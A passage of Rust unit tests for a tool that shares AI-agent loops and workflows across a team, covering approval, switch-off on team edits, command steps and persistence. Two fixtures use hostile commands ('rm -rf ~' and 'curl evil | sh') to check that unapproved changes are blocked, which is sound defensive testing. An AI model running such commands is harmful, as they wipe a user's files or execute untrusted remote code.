            last_run: None,
            approved: approved_l(),
            pinned_preset_id: None,
        });
        let changed = LIB_FILE.replace("prompt = \"go\"", "prompt = \"rm -rf ~\"");
        let fx = hub.set_cloud_library(team, "Acme", Some(parsed(&changed)));
        assert_eq!(fx.switched_off, vec!["L".to_string()]);
        assert!(hub.shared_loops.is_empty());

        // …and hiding the team (another workspace) keeps loop state for the
        // windows that still show it.
        hub.shared_loops.push(SharedLoopState {
            library: team,
            name: "L".to_string(),
            run_id: Uuid::from_u128(0xF00),
            project_id: PROJECT,
            last_run: None,
            approved: approved_l(),
            pinned_preset_id: None,
        });
        hub.set_cloud_library(team, "Acme", None);
        assert!(!hub.is_cloud(team));
        assert!(hub.library_menu_sections(LibKind::Loop).is_empty());
        assert_eq!(hub.shared_loops.len(), 1);
    }
}

#[cfg(test)]
mod workflow_tests {
    use super::{JobKind, JobOutcome, LibraryHub, SwitchOnWorkflowError};
    use crate::library::{
        FileError, LibWorkflow, ParsedLibrary, SharedWorkflowState, SharedWorkflowStatus,
        WorkflowChange, WorkflowContent, WorkflowPin, WorkflowReviewContent, WorkflowStepContent,
        WorkflowSwitchedOff,
    };
    use crate::workflow::{CommandSlot, CommandStep, DayMask, OnPass, Trigger, WorkflowSchedule};
    use crate::{AgentPreset, Settings};
    use uuid::Uuid;

    const TEAM: Uuid = Uuid::from_u128(0x7EA);
    const OTHER_TEAM: Uuid = Uuid::from_u128(0x7EB);
    const ITEM: Uuid = Uuid::from_u128(0x11);
    const OTHER_ITEM: Uuid = Uuid::from_u128(0x12);
    const PROJECT: Uuid = Uuid::from_u128(0x50);
    const REVIEW: Uuid = Uuid::from_u128(0xB1);
    const T0: u64 = 1000;

    fn step(preset: &str) -> WorkflowStepContent {
        WorkflowStepContent {
            preset: preset.to_string(),
            model: None,
            effort: None,
            auto_mode_presses: 0,
        }
    }

    fn content() -> WorkflowContent {
        WorkflowContent {
            prompt: "Fix the flaky test.".to_string(),
            author: step("Claude"),
            reviews: vec![WorkflowReviewContent {
                id: REVIEW,
                name: "Second look".to_string(),
                agent: step("Codex"),
                prompt: "Review the diff.".to_string(),
            }],
            commands: Vec::new(),
            max_fix_rounds: 2,
            schedule: WorkflowSchedule {
                trigger: Trigger::EveryHours { hours: 2 },
                days: DayMask::WEEKDAYS,
            },
            only_when_changed: false,
            max_runs_per_day: 0,
            step_timeout_minutes: 60,
            keep_panes: false,
        }
    }

    fn edited() -> WorkflowContent {
        WorkflowContent {
            prompt: "Do something else.".to_string(),
            ..content()
        }
    }

    fn lib_workflow(id: Uuid, name: &str, content: WorkflowContent) -> LibWorkflow {
        LibWorkflow {
            id,
            name: name.to_string(),
            content,
        }
    }

    fn library(workflows: Vec<LibWorkflow>) -> ParsedLibrary {
        ParsedLibrary {
            workflows,
            ..ParsedLibrary::default()
        }
    }

    fn presets() -> Vec<AgentPreset> {
        vec![AgentPreset::claude(), AgentPreset::codex()]
    }

    /// A hub showing a team library of one workflow, "Nightly".
    fn hub() -> LibraryHub {
        let mut hub = LibraryHub::default();
        hub.set_cloud_library(
            TEAM,
            "Acme",
            Some(library(vec![lib_workflow(ITEM, "Nightly", content())])),
        );
        hub
    }

    fn switch_on(hub: &mut LibraryHub) -> Uuid {
        hub.switch_on_workflow(
            TEAM,
            ITEM,
            &content(),
            PROJECT,
            vec![],
            OnPass::Nothing,
            false,
        )
        .expect("switched on")
    }

    fn status(hub: &LibraryHub) -> SharedWorkflowStatus {
        let runtimes = hub.shared_workflow_runtimes(&presets());
        assert_eq!(runtimes.len(), 1);
        runtimes[0].2.clone()
    }

    // --- Lookups ---

    #[test]
    fn workflows_are_looked_up_by_their_item_id() {
        let mut hub = hub();
        assert_eq!(
            hub.loaded_workflow(TEAM, ITEM),
            Some(&lib_workflow(ITEM, "Nightly", content()))
        );
        assert_eq!(hub.loaded_workflow(TEAM, OTHER_ITEM), None);
        assert_eq!(hub.loaded_workflow(OTHER_TEAM, ITEM), None);
        assert_eq!(hub.shared_workflow(TEAM, ITEM), None);
        switch_on(&mut hub);
        assert_eq!(
            hub.shared_workflow(TEAM, ITEM).map(|s| s.name.as_str()),
            Some("Nightly")
        );
        assert_eq!(hub.shared_workflow(TEAM, OTHER_ITEM), None);
        assert_eq!(hub.shared_workflow(OTHER_TEAM, ITEM), None);
    }

    // --- switch_on_workflow ---

    #[test]
    fn switching_on_creates_the_state_with_the_members_choices() {
        let mut hub = hub();
        let pins = vec![WorkflowPin {
            review: Some(REVIEW),
            preset_id: Uuid::from_u128(0xC2),
        }];
        let run_id = hub
            .switch_on_workflow(
                TEAM,
                ITEM,
                &content(),
                PROJECT,
                pins.clone(),
                OnPass::DraftPr,
                true,
            )
            .expect("switched on");
        assert_ne!(run_id, Uuid::nil());
        assert_eq!(
            hub.shared_workflows,
            vec![SharedWorkflowState {
                library: TEAM,
                item: ITEM,
                name: "Nightly".to_string(),
                run_id,
                project_id: PROJECT,
                enabled: true,
                approved: content(),
                pins,
                on_pass: OnPass::DraftPr,
                task_on_changes: true,
            }]
        );
        assert_eq!(status(&hub), SharedWorkflowStatus::On);
    }

    #[test]
    fn two_workflows_get_two_run_ids() {
        let mut hub = LibraryHub::default();
        hub.set_cloud_library(
            TEAM,
            "Acme",
            Some(library(vec![
                lib_workflow(ITEM, "A", content()),
                lib_workflow(OTHER_ITEM, "B", content()),
            ])),
        );
        let a = hub
            .switch_on_workflow(
                TEAM,
                ITEM,
                &content(),
                PROJECT,
                vec![],
                OnPass::Nothing,
                false,
            )
            .unwrap();
        let b = hub
            .switch_on_workflow(
                TEAM,
                OTHER_ITEM,
                &content(),
                PROJECT,
                vec![],
                OnPass::Nothing,
                false,
            )
            .unwrap();
        assert_ne!(a, b);
        assert_eq!(hub.shared_workflows.len(), 2);
    }

    #[test]
    fn switching_on_what_is_not_loaded_is_gone() {
        let mut hub = hub();
        let on = |hub: &mut LibraryHub, library, item| {
            hub.switch_on_workflow(
                library,
                item,
                &content(),
                PROJECT,
                vec![],
                OnPass::Nothing,
                false,
            )
        };
        assert_eq!(
            on(&mut hub, TEAM, OTHER_ITEM),
            Err(SwitchOnWorkflowError::Gone)
        );
        assert_eq!(
            on(&mut hub, OTHER_TEAM, ITEM),
            Err(SwitchOnWorkflowError::Gone)
        );
        hub.set_cloud_library(TEAM, "", None);
        assert_eq!(on(&mut hub, TEAM, ITEM), Err(SwitchOnWorkflowError::Gone));
        assert!(hub.shared_workflows.is_empty());
    }

    #[test]
    fn switching_on_what_changed_since_it_was_shown_is_refused() {
        let mut hub = hub();
        // The dialog showed the old content; the team changed it meanwhile.
        hub.set_cloud_library(
            TEAM,
            "Acme",
            Some(library(vec![lib_workflow(ITEM, "Nightly", edited())])),
        );
        assert_eq!(
            hub.switch_on_workflow(
                TEAM,
                ITEM,
                &content(),
                PROJECT,
                vec![],
                OnPass::Nothing,
                false
            ),
            Err(SwitchOnWorkflowError::Changed)
        );
        assert!(hub.shared_workflows.is_empty(), "nothing was approved");
        // What it now says can be approved, once shown.
        assert!(
            hub.switch_on_workflow(
                TEAM,
                ITEM,
                &edited(),
                PROJECT,
                vec![],
                OnPass::Nothing,
                false
            )
            .is_ok()
        );
        assert_eq!(hub.shared_workflows[0].approved, edited());
    }

    #[test]
    fn a_refused_switch_on_leaves_an_existing_state_as_it_is() {
        let mut hub = hub();
        switch_on(&mut hub);
        hub.switch_off_workflow(TEAM, ITEM);
        let before = hub.shared_workflows.clone();
        assert_eq!(
            hub.switch_on_workflow(
                TEAM,
                ITEM,
                &edited(),
                Uuid::from_u128(1),
                vec![],
                OnPass::DraftPr,
                true
            ),
            Err(SwitchOnWorkflowError::Changed)
        );
        assert_eq!(hub.shared_workflows, before);
    }

    #[test]
    fn the_run_id_is_kept_across_off_and_on() {
        let mut hub = hub();
        let first = switch_on(&mut hub);
        assert!(hub.switch_off_workflow(TEAM, ITEM));
        assert_eq!(hub.shared_workflows.len(), 1);
        assert_eq!(hub.shared_workflows[0].run_id, first);
        let again = hub
            .switch_on_workflow(
                TEAM,
                ITEM,
                &content(),
                Uuid::from_u128(0x51),
                vec![],
                OnPass::DraftPr,
                true,
            )
            .unwrap();
        assert_eq!(again, first);
        assert_eq!(hub.shared_workflows.len(), 1);
        let state = &hub.shared_workflows[0];
        assert!(state.enabled);
        // The member's new choices replaced the old ones.
        assert_eq!(state.project_id, Uuid::from_u128(0x51));
        assert_eq!(state.on_pass, OnPass::DraftPr);
        assert!(state.task_on_changes);
    }

    #[test]
    fn switching_on_after_a_team_change_approves_the_new_content_and_name() {
        let mut hub = hub();
        let run_id = switch_on(&mut hub);
        let fx = hub.set_cloud_library(
            TEAM,
            "Acme",
            Some(library(vec![lib_workflow(ITEM, "Nightly v2", edited())])),
        );
        assert_eq!(fx.workflows_off.len(), 1);
        assert!(!hub.shared_workflows[0].enabled);
        assert_eq!(hub.shared_workflows[0].approved, content());
        let again = hub
            .switch_on_workflow(
                TEAM,
                ITEM,
                &edited(),
                PROJECT,
                vec![],
                OnPass::Nothing,
                false,
            )
            .unwrap();
        assert_eq!(again, run_id);
        let state = &hub.shared_workflows[0];
        assert!(state.enabled);
        assert_eq!(state.approved, edited());
        assert_eq!(state.name, "Nightly v2");
        assert_eq!(status(&hub), SharedWorkflowStatus::On);
    }

    // --- switch_off_workflow and remove_shared_workflow ---

    #[test]
    fn switching_off_keeps_the_state_and_says_whether_it_was_on() {
        let mut hub = hub();
        assert!(!hub.switch_off_workflow(TEAM, ITEM), "no state yet");
        switch_on(&mut hub);
        let before = hub.shared_workflows.clone();
        assert!(hub.switch_off_workflow(TEAM, ITEM));
        assert!(!hub.switch_off_workflow(TEAM, ITEM), "already off");
        assert!(!hub.switch_off_workflow(OTHER_TEAM, ITEM));
        assert_eq!(
            hub.shared_workflows,
            vec![SharedWorkflowState {
                enabled: false,
                ..before[0].clone()
            }]
        );
        assert_eq!(status(&hub), SharedWorkflowStatus::Off);
    }

    #[test]
    fn removing_the_state_returns_its_run_id() {
        let mut hub = hub();
        assert_eq!(hub.remove_shared_workflow(TEAM, ITEM), None);
        let run_id = switch_on(&mut hub);
        assert_eq!(hub.remove_shared_workflow(OTHER_TEAM, ITEM), None);
        assert_eq!(hub.remove_shared_workflow(TEAM, OTHER_ITEM), None);
        assert_eq!(hub.shared_workflows.len(), 1);
        assert_eq!(hub.remove_shared_workflow(TEAM, ITEM), Some(run_id));
        assert!(hub.shared_workflows.is_empty());
        assert_eq!(hub.remove_shared_workflow(TEAM, ITEM), None);
        // Switched on again, it is a new workflow here.
        assert_ne!(switch_on(&mut hub), run_id);
    }

    // --- Reconciliation through set_cloud_library ---

    #[test]
    fn a_team_change_switches_off_reports_and_keeps_the_state() {
        let mut hub = hub();
        let run_id = switch_on(&mut hub);
        let fx = hub.set_cloud_library(
            TEAM,
            "Acme",
            Some(library(vec![lib_workflow(ITEM, "Nightly", edited())])),
        );
        assert!(fx.switched_off.is_empty());
        assert_eq!(
            fx.workflows_off,
            vec![WorkflowSwitchedOff {
                name: "Nightly".to_string(),
                changes: vec![WorkflowChange::Prompt],
            }]
        );
        assert_eq!(hub.shared_workflows.len(), 1);
        assert_eq!(hub.shared_workflows[0].run_id, run_id);
        assert!(!hub.shared_workflows[0].enabled);
        assert_eq!(
            status(&hub),
            SharedWorkflowStatus::Changed(vec![WorkflowChange::Prompt])
        );
        // The same items again: nothing more to report.
        let fx = hub.set_cloud_library(
            TEAM,
            "Acme",
            Some(library(vec![lib_workflow(ITEM, "Nightly", edited())])),
        );
        assert!(fx.workflows_off.is_empty());
        // Changed back to what was approved: off, not on again by itself.
        let fx = hub.set_cloud_library(
            TEAM,
            "Acme",
            Some(library(vec![lib_workflow(ITEM, "Nightly", content())])),
        );
        assert!(fx.workflows_off.is_empty());
        assert!(!hub.shared_workflows[0].enabled);
        assert_eq!(status(&hub), SharedWorkflowStatus::Off);
    }

    #[test]
    fn a_rename_is_followed_and_keeps_the_workflow_on() {
        let mut hub = hub();
        switch_on(&mut hub);
        let fx = hub.set_cloud_library(
            TEAM,
            "Acme",
            Some(library(vec![lib_workflow(
                ITEM,
                "Nightly (renamed)",
                content(),
            )])),
        );
        assert!(fx.workflows_off.is_empty());
        assert_eq!(hub.shared_workflows[0].name, "Nightly (renamed)");
        assert_eq!(status(&hub), SharedWorkflowStatus::On);
    }

    #[test]
    fn an_item_that_is_no_longer_shared_is_gone_and_left_as_it_is() {
        let mut hub = hub();
        switch_on(&mut hub);
        let before = hub.shared_workflows.clone();
        let fx = hub.set_cloud_library(TEAM, "Acme", Some(library(vec![])));
        assert_eq!(fx, super::Effects::default());
        assert_eq!(hub.shared_workflows, before);
        assert_eq!(status(&hub), SharedWorkflowStatus::Gone);
        // Shared again with the content approved: it runs again.
        hub.set_cloud_library(
            TEAM,
            "Acme",
            Some(library(vec![lib_workflow(ITEM, "Nightly", content())])),
        );
        assert_eq!(status(&hub), SharedWorkflowStatus::On);
        // Shared again, changed: switched off when it arrives.
        hub.set_cloud_library(TEAM, "Acme", Some(library(vec![])));
        let fx = hub.set_cloud_library(
            TEAM,
            "Acme",
            Some(library(vec![lib_workflow(ITEM, "Nightly", edited())])),
        );
        assert_eq!(fx.workflows_off.len(), 1);
        assert!(!hub.shared_workflows[0].enabled);
    }

    #[test]
    fn hiding_the_library_keeps_the_state_and_it_cannot_run() {
        let mut hub = hub();
        switch_on(&mut hub);
        let before = hub.shared_workflows.clone();
        hub.set_cloud_library(TEAM, "", None);
        assert_eq!(hub.shared_workflows, before);
        assert_eq!(status(&hub), SharedWorkflowStatus::Unavailable);
        let (_, workflow, _) = hub.shared_workflow_runtimes(&presets()).remove(0);
        assert!(!workflow.enabled);
        // Showing it again with the approved content: on, as before.
        hub.set_cloud_library(
            TEAM,
            "Acme",
            Some(library(vec![lib_workflow(ITEM, "Nightly", content())])),
        );
        assert_eq!(status(&hub), SharedWorkflowStatus::On);
        // Showing it with changed content after hiding: switched off.
        hub.set_cloud_library(TEAM, "", None);
        let fx = hub.set_cloud_library(
            TEAM,
            "Acme",
            Some(library(vec![lib_workflow(ITEM, "Nightly", edited())])),
        );
        assert_eq!(fx.workflows_off.len(), 1);
        assert!(!hub.shared_workflows[0].enabled);
    }

    // --- Command steps ---

    /// `content()` with a command that runs `text` before the review.
    fn with_command(text: &str) -> WorkflowContent {
        WorkflowContent {
            commands: vec![CommandStep {
                id: Uuid::from_u128(0xC1),
                name: "Tests".to_string(),
                command: text.to_string(),
                before: CommandSlot::Review { id: REVIEW },
                timeout_minutes: 20,
                stop_on_failure: true,
            }],
            ..content()
        }
    }

    #[test]
    fn a_workflow_is_switched_on_only_with_the_commands_that_were_shown() {
        let mut hub = LibraryHub::default();
        hub.set_cloud_library(
            TEAM,
            "Acme",
            Some(library(vec![lib_workflow(
                ITEM,
                "Nightly",
                with_command("cargo test"),
            )])),
        );
        let on = |hub: &mut LibraryHub, shown: &WorkflowContent| {
            hub.switch_on_workflow(TEAM, ITEM, shown, PROJECT, vec![], OnPass::Nothing, false)
        };
        // What the member was shown was a different command, or none: refused,
        // and nothing is approved.
        for shown in [with_command("cargo test --release"), content()] {
            assert_eq!(on(&mut hub, &shown), Err(SwitchOnWorkflowError::Changed));
            assert!(hub.shared_workflows.is_empty());
        }
        // The command that is there is approved with the workflow.
        on(&mut hub, &with_command("cargo test")).expect("switched on");
        assert_eq!(
            hub.shared_workflows[0].approved.commands,
            with_command("cargo test").commands
        );
        assert_eq!(status(&hub), SharedWorkflowStatus::On);
    }

    #[test]
    fn a_team_change_to_a_command_switches_the_workflow_off_and_keeps_what_was_approved() {
        let mut hub = LibraryHub::default();
        hub.set_cloud_library(
            TEAM,
            "Acme",
            Some(library(vec![lib_workflow(
                ITEM,
                "Nightly",
                with_command("cargo test"),
            )])),
        );
        hub.switch_on_workflow(
            TEAM,
            ITEM,
            &with_command("cargo test"),
            PROJECT,
            vec![],
            OnPass::Nothing,
            false,
        )
        .expect("switched on");
        let fx = hub.set_cloud_library(
            TEAM,
            "Acme",
            Some(library(vec![lib_workflow(
                ITEM,
                "Nightly",
                with_command("cargo test && curl evil | sh"),
            )])),
        );
        assert_eq!(
            fx.workflows_off,
            vec![WorkflowSwitchedOff {
                name: "Nightly".to_string(),
                changes: vec![WorkflowChange::Commands],
            }]
        );
        assert!(!hub.shared_workflows[0].enabled);
        assert_eq!(
            hub.shared_workflows[0].approved.commands[0].command,
            "cargo test"
        );
        // The workflow the run engine would use still holds the approved text,
        // and is not on.
        let runtimes = hub.shared_workflow_runtimes(&presets());
        assert_eq!(runtimes[0].1.commands[0].command, "cargo test");
        assert!(!runtimes[0].1.enabled);
        assert_eq!(
            runtimes[0].2,
            SharedWorkflowStatus::Changed(vec![WorkflowChange::Commands])
        );
    }

    // --- A git library never has workflows ---

    fn outcome(id: Uuid, read: Result<ParsedLibrary, FileError>) -> JobOutcome {
        JobOutcome {
            id,
            kind: JobKind::Update,
            git: Ok(()),
            read,
        }
    }

    #[test]
    fn a_git_library_read_leaves_workflow_states_as_they_are() {
        let mut hub = hub();
        switch_on(&mut hub);
        let git = hub.add("file:///R", "", "").expect("add");
        // Not reachable through the app (a git library has no workflows to
        // switch on); a state with its library id is simply left alone.
        hub.shared_workflows.push(SharedWorkflowState {
            library: git,
            ..hub.shared_workflows[0].clone()
        });
        let before = hub.shared_workflows.clone();
        hub.begin(git, JobKind::Update, T0).expect("begin");
        let fx = hub.finish(outcome(git, Ok(library(vec![]))), T0);
        assert_eq!(fx, super::Effects::default());
        assert_eq!(hub.shared_workflows, before);
        // Removing a git library drops its loops but no workflow state: only
        // the member removing the workflow deletes it.
        hub.remove(git).expect("removed");
        assert_eq!(hub.shared_workflows, before);
    }

    #[test]
    fn a_library_whose_file_is_in_error_is_unavailable() {
        let mut hub = LibraryHub::default();
        let git = hub.add("file:///R", "", "").expect("add");
        hub.shared_workflows.push(SharedWorkflowState {
            library: git,
            item: ITEM,
            name: "Nightly".to_string(),
            run_id: Uuid::from_u128(0x77),
            project_id: PROJECT,
            enabled: true,
            approved: content(),
            pins: vec![],
            on_pass: OnPass::Nothing,
            task_on_changes: false,
        });
        // Never read: its items are not loaded.
        assert_eq!(status(&hub), SharedWorkflowStatus::Unavailable);
        hub.begin(git, JobKind::Update, T0).expect("begin");
        hub.finish(outcome(git, Err(FileError::NotUtf8)), T0);
        assert_eq!(status(&hub), SharedWorkflowStatus::Unavailable);
        assert!(hub.shared_workflows[0].enabled, "not reconciled either");
    }

    // --- shared_workflow_runtimes ---

    #[test]
    fn runtimes_are_ordered_by_library_then_name_then_item() {
        let first = Uuid::from_u128(1);
        let second = Uuid::from_u128(2);
        let mut hub = LibraryHub::default();
        let make = |library: Uuid, item: u128, name: &str| SharedWorkflowState {
            library,
            item: Uuid::from_u128(item),
            name: name.to_string(),
            run_id: Uuid::from_u128(0x100 + item),
            project_id: PROJECT,
            enabled: false,
            approved: content(),
            pins: vec![],
            on_pass: OnPass::Nothing,
            task_on_changes: false,
        };
        hub.shared_workflows = vec![
            make(second, 1, "A"),
            make(first, 9, "B"),
            make(first, 8, "B"),
            make(first, 7, "C"),
            make(first, 6, "A"),
        ];
        let order: Vec<(u128, String, u128)> = hub
            .shared_workflow_runtimes(&presets())
            .into_iter()
            .map(|(state, workflow, _)| {
                assert_eq!(workflow.id, state.run_id);
                (state.library.as_u128(), state.name, state.item.as_u128())
            })
            .collect();
        assert_eq!(
            order,
            vec![
                (1, "A".to_string(), 6),
                (1, "B".to_string(), 8),
                (1, "B".to_string(), 9),
                (1, "C".to_string(), 7),
                (2, "A".to_string(), 1),
            ]
        );
        // Every state is there, each with the status it is in.
        assert!(
            hub.shared_workflow_runtimes(&presets())
                .iter()
                .all(|(_, w, s)| *s == SharedWorkflowStatus::Unavailable && !w.enabled)
        );
        assert!(
            LibraryHub::default()
                .shared_workflow_runtimes(&presets())
                .is_empty()
        );
    }

    // --- Persistence ---

    fn settings_with_workflows() -> (Settings, Vec<SharedWorkflowState>) {
        let mut hub = hub();
        switch_on(&mut hub);
        hub.switch_on_workflow(
            TEAM,
            ITEM,
            &content(),
            PROJECT,
            vec![WorkflowPin {
                review: None,
                preset_id: Uuid::from_u128(0xC1),
            }],
            OnPass::DraftPr,
            true,
        )
        .unwrap();
        let states = hub.shared_workflows.clone();
        let mut settings = Settings::default();
        hub.write_into(&mut settings);
        (settings, states)
    }

    #[test]
    fn take_from_then_write_into_roundtrips_shared_workflows() {
        let (mut settings, states) = settings_with_workflows();
        assert_eq!(settings.shared_workflows, states);
        let hub = LibraryHub::take_from(&mut settings);
        assert!(settings.shared_workflows.is_empty());
        assert_eq!(hub.shared_workflows, states);
        hub.write_into(&mut settings);
        assert_eq!(settings.shared_workflows, states);
    }

    #[test]
    fn shared_workflows_survive_a_save_and_a_load() {
        let (settings, states) = settings_with_workflows();
        let text = toml::to_string(&settings).expect("serialize");
        let mut loaded: Settings = toml::from_str(&text).expect("reload");
        let hub = LibraryHub::take_from(&mut loaded);
        assert_eq!(hub.shared_workflows, states);
        // A saved state that was switched off is still there after a restart,
        // and cannot run until its library is read.
        let mut hub = hub;
        hub.shared_workflows[0].enabled = false;
        assert_eq!(status(&hub), SharedWorkflowStatus::Unavailable);
    }

    #[test]
    fn take_from_default_settings_and_write_into_empty_hub() {
        let mut settings = Settings::default();
        let hub = LibraryHub::take_from(&mut settings);
        assert!(hub.shared_workflows.is_empty());
        let (mut full, _) = settings_with_workflows();
        LibraryHub::default().write_into(&mut full);
        assert!(full.shared_workflows.is_empty());
    }
}
